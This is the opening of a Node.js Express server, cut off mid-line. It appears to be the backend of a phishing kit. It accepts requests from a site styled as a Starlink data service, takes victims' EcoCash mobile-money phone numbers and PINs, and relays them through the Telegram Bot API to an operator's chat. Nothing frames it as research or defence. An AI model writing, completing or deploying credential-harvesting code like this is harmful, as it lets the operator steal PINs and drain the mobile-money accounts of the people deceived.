const express = require("express");
const cors = require("cors");
const crypto = require("crypto");

const app = express();
app.use(express.json());
app.use(cors({ origin: "https://star-link-data-solut.onrender.com" }));

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || "change-me-secret";

// In-memory store (use PostgreSQL/Redis in production so restarts keep state)
const submissions = new Map();

async function tgCall(method, body) {
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body)
  });
  return res.json();
}

// 1. Receive Step 1 (+263 phone + PIN) and notify Telegram with inline button
app.post("/api/submissions", async (req, res) => {
  const { ecocash, pin } = req.body;
  if (!ecocash || !pin) return res.status(400).json({ error: "Missing fields" });

  const id = crypto.randomBytes(6
